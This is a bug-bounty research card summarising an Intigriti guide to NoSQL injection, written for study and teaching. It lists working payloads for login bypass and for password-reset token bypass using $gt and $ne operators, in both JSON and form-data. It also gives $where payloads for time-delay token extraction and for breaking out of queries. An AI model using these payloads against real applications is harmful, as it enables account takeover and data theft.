# Intigriti: advanced NoSQLi (SQLi contrast, real sinks, time-delay, second-order)

- **Vuln type / sub-variant:** operator injection (auth bypass), $where JS exec, time-delay blind extraction, second-order.
- **Target type:** login, password-reset token verification, newsletter unsubscribe; JSON body + form-data (parameter arrays).
- **Recon signal:** break syntax OR inject operator; observe content-length/status/header changes. Fuzz `$ { } \ " ` ; %00`.
- **Root cause:** direct concatenation of unsanitized input into a DB query (same as SQLi); operators like `$gt`/`$ne` manipulate filters.
- **Exploitation steps:**
  1. Auth bypass JSON: `{"customer_email":"...","password":{"$gt":""}}` (matches any non-empty password).
  2. Reset-token bypass (real sink `findOne({email,resetPasswordToken:resetToken,...})`): `{"email":"admin@...","token":{"$ne":null},"newPassword":"x"}`.
  3. form-data variant: `email=admin@...&token[$ne]=null&newPassword=x`.
  4. Time-delay exfil via $where: `{"$where":"if(this.token.startsWith('a')){sleep(5000);return true;}else{return true;}"}` -> brute full token.
  5. JS exec (sink concatenates into $where): `email=user@...'+||+TRUE;//&token=` -> `this.email=='user@...'||TRUE;//...` matches all, drops token requirement.
- **Bypasses used:** parameter arrays (`token[$ne]=null`) when the app uses form-data; `||TRUE;//` to comment out trailing conditions.
- **Impact:** auth bypass, reset ANY account's password, mass data manipulation (unsubscribe all), field exfiltration, command execution in severe cases.
- **Bounty:** n/a.
- **Lesson / pattern:** SQLi breaks a query with a tautology string; NoSQLi supplies an OBJECT (`{"$gt":""}`) or breaks into a `$where` JS clause. Second-order: stored input executes later at the query sink. The belief that NoSQL resists injection is false.
- **Source:**
  - Title: NoSQLi: A complete guide to exploiting advanced NoSQLi
  - Author: blackbird-eu (Intigriti)
  - URL: https://www.intigriti.com/researchers/blog/hacking-tools/exploiting-nosql-injection-nosqli-vulnerabilities
  - Date: 2025-04-27
  - Disclosed report: none
  - Raw file: `sources/nosqli/05-intigriti-advanced.md`
